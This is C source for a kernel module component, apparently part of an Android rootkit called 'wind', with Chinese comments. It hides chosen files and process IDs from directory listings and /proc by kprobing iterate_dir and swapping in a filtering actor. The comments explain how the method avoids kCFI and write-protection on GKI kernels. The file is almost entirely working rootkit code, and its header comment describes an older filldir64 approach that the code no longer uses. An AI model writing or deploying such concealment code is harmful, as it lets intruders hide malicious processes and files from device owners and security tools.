/*
 * hide.c — 文件/进程隐藏 (kprobe, CFI 安全)
 *
 * 为什么不 inline hook:
 *   Android GKI 5.x+ 带 CFI (kCFI) + 只读 rodata。直接改函数头会触发
 *   CFI 校验崩溃或写保护页错误。kprobe 走内核断点机制注册回调, 不改
 *   代码段, 天然绕过 CFI。
 *
 * 原理: 钩 filldir64 (getdents64 的目录项回调), 在 pre_handler 里把
 *   目标目录项的名字替换为 "." 并置 namlen=1, 使该条目不再显示原名。
 *   文件隐藏按 basename 匹配, 进程隐藏按纯数字 PID 匹配。
 *
 * 未验证项 (依赖目标内核):
 *   1. filldir64 符号可见性 (需 CONFIG_KALLSYMS_ALL, GKI 通常开启)。
 *   2. filldir64 签名: (struct dir_context *ctx, const char *name,
 *      int namlen, loff_t offset, u64 ino, unsigned d_type)。
 *   3. arm64 参数寄存器: x0..x5 = ctx,name,namlen,offset,ino,d_type。
 *   4. 替换为 "." 的行为需在目标 libc (bionic) 上实测, 部分解析器
 *      可能仍显示空项, 但不显示原名。
 */

#include <linux/kernel.h>
#include <linux/module.h>
#include <linux/kprobes.h>
#include <generated/uapi/linux/version.h>
#include <linux/namei.h>
#include <linux/fs.h>
#include <linux/string.h>
#include <linux/slab.h>
#include <linux/limits.h>
#include <linux/smp.h>
#include <linux/threads.h>
#include <asm/ptrace.h>
#include "process.h"

#define MAX_HIDDEN_FILES 16
#define MAX_HIDDEN_PIDS  64

static char  hidden_files[MAX_HIDDEN_FILES][NAME_MAX];
static int   hidden_file_count = 0;
static pid_t hidden_pids[MAX_HIDDEN_PIDS];
static int   hidden_pid_count = 0;

/*
 * 不再直接 kprobe filldir64/filldir:
 *   1) 它们是 static 符号, 有的内核上挂得上却一次不命中(被内联/换了实现);
 *   2) 64/32 位走不同 actor, 挂错一个就静默失效。
 * 改为 kprobe iterate_dir(struct file *file, struct dir_context *ctx):
 * 进入时把 ctx->actor 换成自己的包装函数, 隐藏项直接跳过, 其余原样转给
 * 真正的 actor。与具体 filldir 实现无关, /proc 的 proc_readdir 也覆盖。
 */
/*
 * filldir_t 的返回类型随内核版本变化(5.x 是 int, 6.x 是 bool)。
 * 用 typeof 从一个 filldir_t 调用表达式推出返回类型, 保证和内核
 * 完全一致 —— 否则 kCFI 会对间接调用做类型哈希校验并 trap。
 */
typedef __typeof__(((filldir_t)0)(NULL, NULL, 0, 0, 0, 0)) hide_ret_t;

static struct kprobe kp_iterate_dir;
static filldir_t hide_orig_actor[NR_CPUS];
#define hide_slot() (&hide_orig_actor[raw_smp_processor_id()])

/* 诊断计数: /sys/module/wind/parameters/diag */
u64 g_wind_hide_hits;
u64 g_wind_hide_calls;
int g_wind_hide_probes;

static bool name_is_hidden(const char *name, int namlen);
static hide_ret_t hide_actor(struct dir_context *ctx, const char *name,
			     int namlen, loff_t offset, u64 ino,
			     unsigned int d_type);

static int iterate_dir_pre(struct kprobe *p, struct pt_regs *regs)
{
	struct dir_context *ctx;

	(void)p;
#if defined(CONFIG_ARM64)
	ctx = (struct dir_context *)regs->regs[1];
#elif defined(CONFIG_X86_64)
	ctx = (struct dir_context *)regs->si;
#else
	return 0;
#endif
	if (!ctx || !ctx->actor || ctx->actor == hide_actor)
		return 0;
	/* 没登记任何隐藏项时不要接管, 免得给全系统的 getdents 加一层间接调用 */
	if (!READ_ONCE(hidden_file_count) && !READ_ONCE(hidden_pid_count))
		return 0;
	*hide_slot() = ctx->actor;
	ctx->actor = hide_actor;
	return 0;
}

static hide_ret_t hide_actor(struct dir_context *ctx, const char *name,
			     int namlen, loff_t offset, u64 ino,
			     unsigned int d_type)
{
	filldir_t orig = *hide_slot();

	g_wind_hide_calls++;
	if (name && namlen > 0 && name_is_hidden(name, namlen)) {
		g_wind_hide_hits++;
		return true;	/* 跳过这一项, 继续枚举 */
	}
	if (!orig)
		return false;
	return orig(ctx, name, namlen, offset, ino, d_type);
}

/* 延迟注册: 首次 hide_* 时注册, 避免符号不可见时模块加载失败 */
static int ensure_registered(void)
{
	int ret;

	if (kp_iterate_dir.addr)
		return 0;

	memset(&kp_iterate_dir, 0, sizeof(kp_iterate_dir));
	kp_iterate_dir.symbol_name = "iterate_dir";
	kp_iterate_dir.pre_handler = iterate_dir_pre;
	ret = register_kprobe(&kp_iterate_dir);
	if (ret) {
		pr_info("[wind-hide] iterate_dir kprobe 失败 %d\n", ret);
		memset(&kp_iterate_dir, 0, sizeof(kp_iterate_dir));
		return ret;
	}
	g_wind_hide_probes = 1;
	pr_info("[wind-hide] kprobe 挂在 iterate_dir addr=%px\n",
		kp_iterate_dir.addr);
	return 0;
}

static bool name_is_hidden(const char *name, int namlen)
{
	int i;

	/* 文件: basename 匹配 */
	for (i = 0; i < hidden_file_count; i++) {
		if (namlen == (int)strlen(hidden_files[i]) &&
		    strncmp(name, hidden_files[i], namlen) == 0)
			return true;
	}

	/* 进程: 纯数字 PID 匹配 */
	if (namlen > 0 && namlen <= 8) {
		char buf[16];
		long v;

		if (namlen >= (int)sizeof(buf))
			return false;
		memcpy(buf, name, namlen);
		buf[namlen] = '\0';
		if (kstrtol(buf, 10, &v) == 0) {
			for (i = 0; i < hidden_pid_count; i++)
				if (hidden_pids[i] == (pid_t)v)
					return true;
		}
	}
	return false;
}

int hide_file(const char *path)
{
	const char *base;
	int i;
	int ret;

	base = strrchr(path, '/');
	base = base ? base + 1 : path;

	if (strlen(base) >= NAME_MAX)
		return -EINVAL;

	if (hidden_file_count >= MAX_HIDDEN_FILES)
		return -ENOSPC;

	/* 已存在则只确保 kprobe 已注册 */
	for (i = 0; i < hidden_file_count; i++)
		if (!strcmp(hidden_files[i], base))
			return ensure_registered();

	strncpy(hidden_files[hidden_file_count++], base, NAME_MAX - 1);
	ret = ensure_registered();
	if (ret)
		pr_info("[wind-hide] hide_file(%s) 注册探针失败 ret=%d\n", base, ret);
	return ret;
}

int hide_process(pid_t pid)
{
	int i;
	int ret;

	if (hidden_pid_count >= MAX_HIDDEN_PIDS)
		return -ENOSPC;

	for (i = 0; i < hidden_pid_count; i++)
		if (hidden_pids[i] == pid)
			return ensure_registered();

	hidden_pids[hidden_pid_count++] = pid;
	ret = ensure_registered();
	pr_info("[wind-hide] hide_process(pid=%d) 探针 ret=%d 已登记=%d\n", pid, ret, hidden_pid_count);
	return ret;
}

int unhide_all(void)
{
	if (kp_iterate_dir.addr) {
		unregister_kprobe(&kp_iterate_dir);
		memset(&kp_iterate_dir, 0, sizeof(kp_iterate_dir));
	}
	g_wind_hide_probes = 0;
	memset(hidden_files, 0, sizeof(hidden_files));
	memset(hidden_pids, 0, sizeof(hidden_pids));
	hidden_file_count = 0;
	hidden_pid_count = 0;
	return 0;
}

MODULE_LICENSE("GPL");
